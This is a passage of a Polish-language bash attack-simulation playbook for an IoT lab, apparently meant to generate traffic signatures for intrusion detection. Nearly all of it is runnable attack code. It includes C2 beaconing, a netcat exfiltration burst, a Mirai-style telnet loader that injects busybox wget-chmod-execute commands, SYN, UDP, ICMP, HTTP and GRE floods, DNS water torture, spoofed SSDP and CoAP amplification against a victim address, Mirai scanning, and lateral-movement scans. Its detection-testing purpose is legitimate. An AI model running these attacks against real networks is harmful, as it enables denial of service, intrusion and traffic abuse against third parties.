    artifact "Niska wariancja Δt, identyczny rozmiar payloadu, ten sam dst_ip"
    warn "Po stronie odbiorcy (C2) uruchom: nc -lk -p $BEACON_PORT   (-k = trzyma port dla wszystkich $BEACON_COUNT połączeń)"
    confirm "Beaconing (~$((BEACON_COUNT*BEACON_INTERVAL))s). Kontynuować?"
    python3 - "$EXTERNAL_IP" "$BEACON_PORT" "$BEACON_COUNT" "$BEACON_INTERVAL" <<'PY'
import socket, sys, time
target, port, count, interval = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])
for i in range(1, count+1):
    try:
        s = socket.create_connection((target, port), timeout=3)
        s.sendall(b"GET /beacon HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n")
        try: s.recv(1024)
        except Exception: pass
        s.close()
        print(f"[{i}/{count}] beacon → {target}:{port} (pełna sesja TCP)")
    except Exception as e:
        print(f"[{i}/{count}] błąd: {e}")
    if i < count:
        time.sleep(interval)
PY
    ok "Zakończono."
}

scn_exfil_burst() {
    require_root; require_cmd nc || return 1
    attack "exfil-burst"
    artifact "Nagły skok tx_bytes >> rx_bytes"
    warn "Po stronie odbiorcy (C2): nc -lk -p $EXFIL_PORT > /dev/null"
    confirm "Wyślę $EXFIL_MB MB na $EXTERNAL_IP:$EXFIL_PORT. Kontynuować?"
    dd if=/dev/urandom bs=1M count="$EXFIL_MB" 2>/dev/null | nc -w 3 "$EXTERNAL_IP" "$EXFIL_PORT"
    ok "Zakończono."
}

scn_mirai_loader() {
    require_root; require_scapy || return 1
    attack "mirai-loader (faza post-exploitation: pobranie + uruchomienie payloadu)"
    log "Loader: $EXTERNAL_IP:$LOADER_PORT$LOADER_BIN  →  cel kompromitacji: $TARGET_IP:23"
    artifact "Wstrzyknięcie komend do powłoki przez Telnet (busybox/wget/tftp/chmod) oraz HTTP GET binarki (.arm/.mips...) z C2 — urządzenie IoT normalnie nigdy tak nie robi"
    warn "Pakiety są spreparowane (Scapy, bez pełnej sesji) — celem jest wygenerowanie sygnatury dla IDS, nie realna infekcja."
    confirm "Wyślę ciąg loadera do $TARGET_IP:23 i GET binarki do $EXTERNAL_IP:$LOADER_PORT. Kontynuować?"
    python3 - "$TARGET_IP" "$EXTERNAL_IP" "$LOADER_PORT" "$LOADER_BIN" <<'PY'
import sys
from scapy.all import IP, TCP, Raw, send
target, c2, port, binpath = sys.argv[1], sys.argv[2], int(sys.argv[3]), sys.argv[4]
# 1) Wstrzyknięcie poleceń powłoki przez Telnet (klasyczny loader Mirai)
cmd = (b"cd /tmp || cd /var; /bin/busybox wget http://%b:%d%b -O dvrHelper; "
       b"/bin/busybox chmod 777 dvrHelper; ./dvrHelper; /bin/busybox rm -f dvrHelper\r\n"
       % (c2.encode(), port, binpath.encode()))
send(IP(dst=target)/TCP(sport=51000, dport=23, flags="PA", seq=1000)/Raw(load=cmd), verbose=0)
# 2) HTTP GET binarki z serwera C2 (rozszerzenie = architektura)
req = (b"GET %b HTTP/1.1\r\nHost: %b\r\nUser-Agent: Hello-World\r\n\r\n"
       % (binpath.encode(), c2.encode()))
send(IP(dst=c2)/TCP(sport=51001, dport=port, flags="PA", seq=2000)/Raw(load=req), verbose=0)
print(f"[+] Wysłano loader (telnet inject → {target}:23) oraz GET {binpath} → {c2}:{port}")
PY
    ok "Zakończono."
}

# ============================================================================
#  BLOK 4 — DOS (L3/L4/L7)
# ============================================================================
scn_syn_flood() {
    require_root; require_cmd hping3 || return 1
    attack "syn-flood"
    artifact "Wzrost PPS, wysoki SYN/ACK ratio, brak pełnych sesji"
    confirm "SYN flood ${FLOOD_DURATION}s → $TARGET_IP. Kontynuować?"
    timeout "$FLOOD_DURATION" hping3 -S --flood -p 80 --rand-source "$TARGET_IP"
    ok "Zakończono."
}

scn_udp_flood() {
    require_root; require_cmd hping3 || return 1
    attack "udp-flood"
    artifact "Masowe UDP bez ruchu powrotnego"
    confirm "UDP flood ${FLOOD_DURATION}s. Kontynuować?"
    timeout "$FLOOD_DURATION" hping3 -2 --flood -p 53 -d 1000 "$TARGET_IP"
    ok "Zakończono."
}

scn_icmp_flood() {
    require_root; require_cmd hping3 || return 1
    attack "icmp-flood"
    artifact "Skok liczby ICMP Echo Request"
    confirm "ICMP flood ${FLOOD_DURATION}s. Kontynuować?"
    timeout "$FLOOD_DURATION" hping3 -1 --flood -d 56 "$TARGET_IP"
    ok "Zakończono."
}

scn_http_flood() {
    require_root; require_cmd python3 || return 1
    attack "http-flood (L7 GET flood)"
    log "Cel: $TARGET_IP:80 | ${FLOOD_DURATION}s | 20 wątków"
    artifact "Lawina żądań HTTP GET z jednego źródła do jednego celu (warstwa L7, pełne sesje TCP)"
    warn "Cel ($TARGET_IP) musi mieć uruchomioną usługę HTTP na porcie 80."
    confirm "HTTP GET flood ${FLOOD_DURATION}s → $TARGET_IP:80. Kontynuować?"
    python3 - "$TARGET_IP" "$FLOOD_DURATION" <<'PY'
import sys, time, socket, threading
target, dur = sys.argv[1], int(sys.argv[2])
end = time.time() + dur
count = 0
lock = threading.Lock()
req = b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\nUser-Agent: flood\r\n\r\n"
def worker():
    global count
    while time.time() < end:
        try:
            s = socket.create_connection((target, 80), timeout=2)
            s.sendall(req)
            try: s.recv(256)
            except Exception: pass
            s.close()
            with lock: count += 1
        except Exception:
            time.sleep(0.05)
threads = [threading.Thread(target=worker) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]
print(f"[+] Wysłano ~{count} żądań HTTP GET")
PY
    ok "Zakończono."
}

scn_dns_water_torture() {
    require_root; require_scapy || return 1
    attack "dns-water-torture (losowe subdomeny jednej domeny)"
    log "Resolver: $GATEWAY_IP:53 | domena ofiary: $WATER_TORTURE_DOMAIN | $WATER_TORTURE_COUNT zapytań"
    artifact "Wiele zapytań o losowe, nieistniejące subdomeny JEDNEJ domeny → atak na autorytatywny DNS ofiary (nie tunel)"
    confirm "Wyślę $WATER_TORTURE_COUNT zapytań DNS o losowe subdomeny $WATER_TORTURE_DOMAIN do $GATEWAY_IP. Kontynuować?"
    python3 - "$GATEWAY_IP" "$WATER_TORTURE_DOMAIN" "$WATER_TORTURE_COUNT" <<'PY'
import sys, random, string
from scapy.all import IP, UDP, DNS, DNSQR, send
resolver, domain, count = sys.argv[1], sys.argv[2], int(sys.argv[3])
pkts = []
for _ in range(count):
    sub = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(12))
    pkts.append(IP(dst=resolver)/UDP(sport=random.randint(1024, 65535), dport=53)/
                DNS(rd=1, qd=DNSQR(qname=f"{sub}.{domain}")))
send(pkts, verbose=0)
print(f"[+] Wysłano {len(pkts)} zapytań o losowe subdomeny {domain}")
PY
    ok "Zakończono."
}

scn_ttl1_flood() {
    require_root; require_cmd hping3 || return 1
    attack "ttl1-flood  (cel ZA bramą — router dekrementuje TTL)"
    log "Cel: $EXTERNAL_IP (musi leżeć za bramą $GATEWAY_IP!)"
    warn "Jeśli lab jest air-gapped bez trasy do $EXTERNAL_IP, router nie wygeneruje ICMP TE."
    warn "Wymagane: brama ma default route lub statyczny route do $EXTERNAL_IP."
    artifact "Flood IP.ttl==1; skok CPU routera; ICMP Time Exceeded"
    confirm "TTL=1 flood ${FLOOD_DURATION}s → $EXTERNAL_IP (za bramą). Kontynuować?"
    timeout "$FLOOD_DURATION" hping3 -S -p 80 -t 1 --flood "$EXTERNAL_IP"
    ok "Zakończono."
}

scn_overlap_frags() {
    require_root
    require_scapy || return 1
    attack "overlap-frags  (Scapy z warstwą UDP)"
    artifact "Overlapping fragments, tiny fragments, MF bez kolejnego fragmentu"
    confirm "2 nakładające się fragmenty → $TARGET_IP. Kontynuować?"
    python3 - "$TARGET_IP" <<'PY'
import sys
from scapy.all import IP, UDP, Raw, send
target = sys.argv[1]
fid = 12345
# Fragment 1: offset 0, MF=1, payload = nagłówek UDP + 16 B
frag1 = IP(dst=target, id=fid, flags="MF", frag=0)/UDP(dport=53)/Raw(load=b"A"*16)
# Fragment 2: offset 16 (2*8), MF=0, 24 B — nachodzi na fragment 1
frag2 = IP(dst=target, id=fid, flags=0,  frag=2)/Raw(load=b"B"*24)
send(frag1, verbose=0)
send(frag2, verbose=0)
print(f"[+] Wysłano 2 nakładające się fragmenty IP/UDP do {target}")
PY
    ok "Zakończono."
}

scn_ip_in_ip() {
    require_root; require_scapy || return 1
    attack "ip-in-ip (proto 4)"
    artifact "IP.proto == 4 w sieci IoT"
    confirm "IP-in-IP → $TARGET_IP (inner: $EXTERNAL_IP). Kontynuować?"
    python3 - "$TARGET_IP" "$EXTERNAL_IP" <<'PY'
import sys
from scapy.all import IP, ICMP, send
outer, inner = sys.argv[1], sys.argv[2]
send(IP(dst=outer, proto=4)/IP(dst=inner)/ICMP(), verbose=0)
print(f"[+] Wysłano IP-in-IP: {outer} → ({inner})")
PY
    ok "Zakończono."
}

scn_gre() {
    require_root; require_scapy || return 1
    attack "gre  (Mirai GRE IP Flood, proto 47)"
    log "Cel: $TARGET_IP | inner: $EXTERNAL_IP | ${FLOOD_DURATION}s"
    artifact "Masowe pakiety IP.proto == 47 (GRE) w krótkim czasie — wektor floodu Mirai, nie pojedynczy tunel"
    confirm "GRE IP flood ${FLOOD_DURATION}s → $TARGET_IP. Kontynuować?"
    python3 - "$TARGET_IP" "$EXTERNAL_IP" "$FLOOD_DURATION" <<'PY'
import sys, time
from scapy.all import IP, GRE, ICMP, send
target, inner, dur = sys.argv[1], sys.argv[2], int(sys.argv[3])
pkt = IP(dst=target, proto=47)/GRE()/IP(dst=inner)/ICMP()
end = time.time() + dur
n = 0
while time.time() < end:
    send(pkt, count=200, verbose=0)
    n += 200
print(f"[+] Wysłano ~{n} pakietów GRE (flood): {target} → ({inner})")
PY
    ok "Zakończono."
}

scn_mirai_scan() {
    require_root; require_scapy || return 1
    attack "mirai-scan  (batch send)"
    artifact "TCP.seq == IP.dst (sygnatura Mirai); setki unikalnych dst_ip/src_ip"
    confirm "Mirai scan na $SUBNET (20 hostów, batch send). Kontynuować?"
    python3 - "$SUBNET" <<'PY'
import sys, ipaddress, random
from scapy.all import IP, TCP, send
net = ipaddress.ip_network(sys.argv[1], strict=False)
hosts = list(net.hosts())
random.shuffle(hosts)
hosts = hosts[:20]
pkts = []
for ip in hosts:
    ip_int = int(ip) & 0xFFFFFFFF
    pkts.append(IP(dst=str(ip))/TCP(dport=23, flags="S", seq=ip_int))
send(pkts, verbose=0)
print(f"[+] Wysłano batch {len(pkts)} pakietów SYN (seq=dst_ip)")
PY
    ok "Zakończono."
}

# ============================================================================
#  BLOK 5 — PROTOKOŁY IoT L7
# ============================================================================
scn_mqtt_anon() {
    require_root
    require_cmd mosquitto_sub mosquitto-clients || return 1
    attack "mqtt-anon  (anonimowy MQTT + wildcard '#' subscribe)"
    log "Broker: $TARGET_IP:1883"
    artifact "Sesja MQTT bez auth + SUBSCRIBE na '#', po której przychodzą wiadomości z innych tematów"
    confirm "Próba anonimowego MQTT i subscribe '#'. Kontynuować?"

    local rc
    timeout 8 mosquitto_sub -h "$TARGET_IP" -p 1883 -t '#' -v -C 20 2>&1 | head -50
    rc="${PIPESTATUS[0]}"

    if [[ "$rc" -eq 0 ]]; then
        ok "Broker przyjął anonimowe połączenie i dostarczył 20 wiadomości (PODATNY)."
    elif [[ "$rc" -eq 124 ]]; then
        warn "Połączenie nawiązane, ale timeout zanim przyszło 20 wiadomości (broker prawdopodobnie podatny, ale mało ruchu na '#' — sprawdź log)."
    else
        warn "Połączenie odrzucone (broker wymaga auth lub niedostępny), rc=$rc."
    fi
    ok "Zakończono."
}

scn_modbus_scan() {
    require_root; require_cmd nmap || return 1
    attack "modbus-scan  (Modbus/TCP discover)"
    artifact "Zapytania Modbus do portu 502 + odpowiedzi z danymi rejestrów"
    confirm "Modbus discover na $TARGET_IP:502. Kontynuować?"
    nmap -p 502 -Pn --host-timeout 30s --script modbus-discover "$TARGET_IP" || true
    ok "Zakończono."
}

scn_rtsp_probe() {
    require_root; require_cmd nc || return 1
    attack "rtsp-probe (OPTIONS)"
    artifact "Zapytanie RTSP OPTIONS (port 554) + odpowiedź z Public: DESCRIBE, SETUP..."
    confirm "RTSP OPTIONS → $TARGET_IP:554. Kontynuować?"
    printf 'OPTIONS rtsp://%s:554 RTSP/1.0\r\nCSeq: 1\r\nUser-Agent: Playbook\r\n\r\n' "$TARGET_IP" \
        | nc -w 3 "$TARGET_IP" 554 | head -10 || true
    ok "Zakończono."
}

scn_ssdp_amplify() {
    require_root
    require_scapy || return 1
    attack "ssdp-amplify (M-SEARCH unicast, spoofed src_ip)"
    log "Reflektor (urządzenie IoT z SSDP): $TARGET_IP | Ofiara (spoofed src): $VICTIM_IP"
    artifact "Unicast M-SEARCH do portu 1900 reflektora z src_ip podszytym pod ofiarę; odpowiedź UDP reflektora leci do ofiary i jest znacznie większa niż zapytanie (amplifikacja)"
    warn "To prawdziwy wektor DRDoS — odpowiedź trafi do $VICTIM_IP, nie do Kali. Upewnij się, że to IP jest pod Twoją kontrolą/obserwacją."
    confirm "Wyślę 60x unicast M-SEARCH do $TARGET_IP:1900 z src=$VICTIM_IP. Kontynuować?"
    python3 - "$TARGET_IP" "$VICTIM_IP" <<'PY'
import sys
from scapy.all import IP, UDP, Raw, send
reflector, victim = sys.argv[1], sys.argv[2]
payload = (b'M-SEARCH * HTTP/1.1\r\n'
           b'HOST: 239.255.255.250:1900\r\n'
           b'MAN: "ssdp:discover"\r\n'
           b'MX: 2\r\n'
           b'ST: ssdp:all\r\n\r\n')
pkt = IP(src=victim, dst=reflector)/UDP(sport=1900, dport=1900)/Raw(load=payload)
send(pkt, count=60, inter=0.2, verbose=0)
print(f"[+] Wysłano 60x unicast M-SEARCH: src={victim} (spoofed) -> {reflector}:1900")
PY
    ok "Zakończono."
}

scn_coap_amplify() {
    require_root; require_scapy || return 1
    attack "coap-amplify (CoAP GET /.well-known/core)"
    log "Reflektor (urządzenie IoT z CoAP): $TARGET_IP:5683 | Ofiara (spoofed src): $VICTIM_IP"
    artifact "Małe zapytanie CoAP GET /.well-known/core (port 5683/UDP) zwraca dużą odpowiedź — wektor reflection/amplification; src_ip podszyty pod ofiarę"
    warn "Odpowiedź reflektora trafi do $VICTIM_IP (spoofed). Upewnij się, że to IP jest pod Twoją kontrolą."
    confirm "Wyślę 60x CoAP GET /.well-known/core do $TARGET_IP:5683 z src=$VICTIM_IP. Kontynuować?"
    python3 - "$TARGET_IP" "$VICTIM_IP" <<'PY'
import sys
from scapy.all import IP, UDP, Raw, send
reflector, victim = sys.argv[1], sys.argv[2]
# CoAP: wersja 1, typ CON, kod 0.01 (GET); opcje Uri-Path: ".well-known" / "core"
coap = b"\x40\x01\x12\x34\xbb.well-known\x04core"
pkt = IP(src=victim, dst=reflector)/UDP(sport=40001, dport=5683)/Raw(load=coap)
send(pkt, count=60, inter=0.1, verbose=0)
print(f"[+] Wysłano 60x CoAP GET /.well-known/core: src={victim} (spoofed) -> {reflector}:5683")
PY
    ok "Zakończono."
}

# ============================================================================
#  BLOK 6 — RUCH BOCZNY
# ============================================================================
scn_lateral_movement() {
    require_root; require_cmd nmap || return 1
    attack "lateral-movement (East-West)"
    log "Skan z $LAB_IFACE w strone $OFFICE_SUBNET (inny VLAN)"
    artifact "Urządzenie IoT/VLAN IoT nawiązuje sesje do innego VLAN-u (ruch boczny)"
    confirm "Skan $OFFICE_SUBNET z interfejsu IoT. Kontynuować?"
    nmap -sn -T4 -e "$LAB_IFACE" "$LATERAL_SCAN_RANGE" || true
    nmap -sS -Pn -T4 -e "$LAB_IFACE" -p 22,80,443,445,3389 --host-timeout 90s "$LATERAL_SCAN_RANGE" || true
    ok "Zakończono."
}

# ============================================================================
#  TRYB SEKWENCYJNY  (--all / --block)
# ============================================================================
run_sequence() {
    local scenarios="$1"
    local total=0 idx=0 passed=0 failed=0 skipped=0
    local -a names=() failed_list=()
    local name
    for name in $scenarios; do names+=("$name"); done
    local n=${#names[@]}
    SKIP_CONFIRM=1   # sekwencja zawsze bez interaktywnych potwierdzeń

    log "iface=$LAB_IFACE target=$TARGET_IP gw=$GATEWAY_IP external=$EXTERNAL_IP"
    log "Scenariuszy w kolejce: $n | pauza między nimi: ${SEQ_GAP}s | log: $LOG_FILE"
    local start_ts; start_ts=$(date +%s)

    for name in "${names[@]}"; do
        idx=$((idx+1)); total=$((total+1))
        if [[ "$RUN_WITH_L2" != "1" && " $L2_BLOCK " == *" $name "* ]]; then
            warn "[$idx/$n] POMINIĘTO (destrukcyjne L2 — użyj --with-l2): $name"
            skipped=$((skipped+1)); continue
        fi
        local fn="scn_${name//-/_}"
        if ! declare -F "$fn" >/dev/null; then
            err "[$idx/$n] Nieznany scenariusz w kolejce: $name"
            failed=$((failed+1)); failed_list+=("$name"); continue
        fi
        echo | tee -a "$LOG_FILE"
        log "──────── START [$idx/$n] $name @ $(date '+%Y-%m-%d %H:%M:%S') ────────"
        "$fn"; local rc=$?
        if [[ $rc -eq 0 ]]; then
            ok "──────── END   [$idx/$n] $name (rc=0) ────────"; passed=$((passed+1))
        else
            warn "──────── END   [$idx/$n] $name (rc=$rc) ────────"
            failed=$((failed+1)); failed_list+=("$name")
        fi
        stty sane 2>/dev/null || true   # przywróć terminal, jeśli narzędzie (yersinia/responder) zostawiło raw mode
        [[ $idx -lt $n ]] && { log "pauza ${SEQ_GAP}s..."; sleep "$SEQ_GAP"; }
    done

    echo | tee -a "$LOG_FILE"
    log "═══════════════ PODSUMOWANIE SEKWENCJI ═══════════════"
    ok  "OK: $passed | BŁĄD: $failed | POMINIĘTO: $skipped | RAZEM: $total"
    [[ ${#failed_list[@]} -gt 0 ]] && warn "Nieudane: ${failed_list[*]}"
    log "Czas całkowity: $(( $(date +%s) - start_ts ))s | log: $LOG_FILE"
}

# ============================================================================
#  DYSPOZYTOR
# ============================================================================
main() {
    local scenario="" run_all=0 run_block=""
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -h|--help)        usage; exit 0;;
            -l|--list)        list_scenarios; exit 0;;
            -c|--check-deps)  check_deps; exit 0;;
            -y|--yes)         SKIP_CONFIRM=1; shift;;
            --all)            run_all=1; shift;;
            --with-l2)        RUN_WITH_L2=1; shift;;
            --block)          run_block="${2:-}"
                              [[ -z "$run_block" ]] && { err "--block wymaga numeru bloku (1-6)."; exit 1; }
                              shift 2;;
            --block=*)        run_block="${1#*=}"; shift;;
            -*)               err "Nieznana opcja: $1"; usage; exit 1;;
            *)                scenario="$1"; shift;;
        esac
    done

    # Tryb: cała sekwencja
    if [[ "$run_all" == "1" ]]; then
        local l2tag=""; [[ "$RUN_WITH_L2" == "1" ]] && l2tag=" + L2"
        attack "TRYB --all (pełna sekwencja${l2tag})"
        local seq="" b
        for b in 1 2 3 4 5 6; do seq+=" ${BLOCK_SCENARIOS[$b]}"; done
        run_sequence "$seq"
        exit 0
    fi

    # Tryb: pojedynczy blok
    if [[ -n "$run_block" ]]; then
        [[ -z "${BLOCK_SCENARIOS[$run_block]:-}" ]] && { err "Nieznany blok: '$run_block' (dozwolone 1-6)."; exit 1; }
        attack "TRYB --block $run_block"
        run_sequence "${BLOCK_SCENARIOS[$run_block]}"
        exit 0
    fi

    # Tryb: pojedynczy scenariusz
    [[ -z "$scenario" ]] && { usage; exit 1; }

    log "Scenariusz: $scenario | log: $LOG_FILE"
    log "iface=$LAB_IFACE target=$TARGET_IP gw=$GATEWAY_IP external=$EXTERNAL_IP"
    echo

    local fn="scn_${scenario//-/_}"
    if declare -F "$fn" >/dev/null; then
        "$fn"
        local rc=$?
        [[ $rc -ne 0 ]] && warn "Scenariusz zakończony kodem $rc."
    else
        err "Nieznany scenariusz: $scenario"
        list_scenarios
        exit 1
    fi
}

main "$@"
